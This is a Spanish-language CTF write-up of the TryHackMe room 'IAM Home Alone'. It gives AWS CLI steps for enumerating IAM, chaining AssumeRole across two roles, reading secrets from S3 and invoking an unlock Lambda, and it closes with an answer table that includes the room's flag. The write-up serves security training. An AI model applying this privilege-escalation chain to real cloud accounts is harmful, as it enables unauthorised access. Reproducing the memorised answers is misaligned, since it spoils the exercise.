# IAM Home Alone

| **Dificultad** | Easy | **Tipo** | CTF (Free Room) | **Slug** | `awssecurity-aoc2026-qajqc5u42z` | | **Link** | [TryHackMe](https://tryhackme.com/room/awssecurity-aoc2026-qajqc5u42z) | | **Sección** | Advent of Cyber Tryhackme | | **Fuente** | texto oficial THM (tasks JSON) + anotaciones propias | | **Componentes** | AWS IAM / STS AssumeRole / Switch Role / S3 / Lambda | | **Impacto** | Día 23 del AoC 2026: enumerar IAM, abusar de `sts:AssumeRole` para pivotar entre roles, leer un bucket S3 y ejecutar una función Lambda para desbloquear la Power Plant |
| **Room ID** | `6a61e406164610a76b5385b3` | **Estado** | Resuelta (tasks proporcionados por el usuario) |


![Icono de la sala](<023 dia 23 - IAM Home Alone.png>)

---

**Contexto:** Día 23 del calendario Advent of Cyber 2026, titulado **"IAM Home Alone"**. McSkidy recupera una cuenta temporal que Techo dejó sin revisar. La cuenta no tiene acceso directo a los controles de la Power Plant, pero sí permisos de enumeración IAM y `sts:AssumeRole` sobre un rol acotado. Encadenando ese rol con otro descubierto en S3, se llega a una función Lambda que desbloquea la planta.

---

## Solucionario

### Día 23: IAM Home Alone

**Explicación:** El acceso inicial permite enumerar usuarios/roles/políticas IAM. La política `TempUserPolicy` concede `sts:AssumeRole` sobre `PowerPlantAuditRole`. Al asumir ese rol (Switch Role en consola), se obtienen permisos de lectura sobre un bucket S3 (`wareville-powerplant-vault-<ACCOUNT_ID>`), donde están `password.txt` y `ops-access.txt`. El segundo archivo revela `PowerPlantOpsRole`, cuyo permiso clave es invocar Lambda. Tras asumir `PowerPlantOpsRole`, se ejecuta `PowerPlantUnlock` con `{"password":"TechoWasHere99"}` y la función devuelve el estado `ACCESS GRANTED` y la flag.

#### 1. Enumeración (IAM)

- En AWS Console (región `us-east-1`) abrir **IAM > Users** y contar usuarios.
- En el usuario proporcionado, revisar **Permissions** y expandir la policy adjunta: buscar `sts:AssumeRole` y anotar el rol permitido.
- En **IAM > Roles**, abrir `PowerPlantAuditRole`: revisar permisos y **Trust relationships** (confía en el usuario temporal).

Comandos equivalentes (CloudShell):

```bash
ACCOUNT_ID=$(aws sts get-caller-identity --query Account --output text)
aws iam list-users
aws iam get-policy-version --policy-arn arn:aws:iam::$ACCOUNT_ID:policy/TempUserPolicy --version-id v1
aws iam list-roles --query "Roles[?starts_with(RoleName,'PowerPlant')].RoleName" --output table
aws iam get-role --role-name PowerPlantAuditRole
```

#### 2. Primer pivot: PowerPlantAuditRole -> S3

- **Switch Role** (menú superior derecho): Account ID propio + rol `PowerPlantAuditRole`.
- Abrir **S3**, entrar al bucket de la cuenta y revisar objetos.
- Descargar/leer `password.txt` y `ops-access.txt`.

```bash
CREDS=$(aws sts assume-role --role-arn arn:aws:iam::$ACCOUNT_ID:role/PowerPlantAuditRole --role-session-name escalation --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
export AWS_ACCESS_KEY_ID=$(echo $CREDS | awk '{print $1}')
export AWS_SECRET_ACCESS_KEY=$(echo $CREDS | awk '{print $2}')
export AWS_SESSION_TOKEN=$(echo $CREDS | awk '{print $3}')
aws s3 ls s3://wareville-powerplant-vault-$ACCOUNT_ID/
aws s3 cp s3://wareville-powerplant-vault-$ACCOUNT_ID/password.txt -
aws s3 cp s3://wareville-powerplant-vault-$ACCOUNT_ID/ops-access.txt -
```

#### 3. Segundo pivot: PowerPlantOpsRole -> Lambda

- Volver a **IAM > Roles** y revisar permisos de `PowerPlantOpsRole` (lista/lee/invoca Lambda).
- **Switch Role** de nuevo usando `PowerPlantOpsRole`.
- Abrir **Lambda > PowerPlantUnlock > Test**.
- Una invocación vacía `{}` devuelve `ACCESS DENIED`.
- Invocar con el código obtenido:

```json
{
  "password": "TechoWasHere99"
}
```

```bash
aws lambda invoke --function-name PowerPlantUnlock --payload '{}' --cli-binary-format raw-in-base64-out response.json && python3 -m json.tool response.json
aws lambda invoke --function-name PowerPlantUnlock --payload '{"password":"TechoWasHere99"}' --cli-binary-format raw-in-base64-out response.json && python3 -m json.tool response.json
```

La respuesta con contraseña válida devuelve `ACCESS GRANTED`, componentes desbloqueados y la flag.

---

| # | Pregunta | Respuesta |
| --- | --- | --- |
| 1 | How many IAM users are there in total in this account? | `6` |
| 2 | What is the name of the first role you found? | `PowerPlantAuditRole` |
| 3 | What is the access code you found inside the vault? | `TechoWasHere99` |
| 4 | What is the name of the second role, the one found in the vault file? | `PowerPlantOpsRole` |
| 5 | What is the flag returned once the Power Plant is unlocked? | `THM{th3_f1n4l_sh0wd0wn}` |

---

**Metodología:**

1. Enumerar usuarios, grupos y policies IAM desde la consola (o CloudShell)
2. Identificar `sts:AssumeRole` en `TempUserPolicy` apuntando a `PowerPlantAuditRole`
3. Asumir `PowerPlantAuditRole` (Switch Role) y enumerar/leer el bucket S3
4. Extraer `password.txt` y `ops-access.txt` para obtener código y siguiente rol
5. Asumir `PowerPlantOpsRole`, invocar `PowerPlantUnlock` con el código y recuperar la flag

**Learning chain:** cuenta temporal con permisos mínimos -> enumeración IAM -> `sts:AssumeRole` -> `PowerPlantAuditRole` -> lectura S3 -> credencial/código + nombre de rol Ops -> `PowerPlantOpsRole` -> invocación Lambda -> desbloqueo de Power Plant

**Lección:** *`AssumeRole` convierte una cuenta de bajo privilegio en un pivote poderoso cuando la cadena de confianza y los permisos están mal acotados. Los secretos en S3 (códigos, nombres de roles operativos) no deben quedar accesibles a roles de "auditoría". Aplicar least privilege, revisar trust policies y evitar que roles de solo lectura puedan leer material sensible reduce este tipo de escalada en la nube.*

**MITRE ATT&CK:**

- T1087.004 - Account Discovery: Cloud Account
- T1069.003 - Permission Groups Discovery: Cloud Groups
- T1526 - Cloud Service Discovery
- T1619 - Cloud Storage Object Discovery
- T1552.005 - Unsecured Credentials: Cloud Instance Metadata / Cloud Secrets (secret in S3 object)
- T1548.005 - Abuse Elevation Control Mechanism: Temporary Elevated Cloud Access

**Fuente:** [TryHackMe - IAM Home Alone (Advent of Cyber 2026, Día 23)](https://tryhackme.com/room/adventofcyber2026) · Tasks JSON proporcionado por el usuario

---

## ?? Descargo de Responsabilidad (Disclaimer)

Este contenido se presenta exclusivamente con fines académicos y educativos.

**Sin Afiliación:** Este espacio no posee ninguna alianza, asociación, patrocinio ni vinculación oficial con TryHackMe.
**Veracidad de los Datos:** La información aquí contenida tiene un propósito ilustrativo y formativo. Los datos, políticas, precios o características de los servicios mencionados pueden variar y no son decididos por TryHackMe en este contexto.
**Referencia Oficial:** Para obtener información precisa, oficial y actualizada, se recomienda encarecidamente visitar el sitio web oficial de TryHackMe (https://tryhackme.com).
**Uso ético:** No fomentamos ni nos responsabilizamos por el uso indebido de esta información fuera de fines educativos o profesionales legítimos.
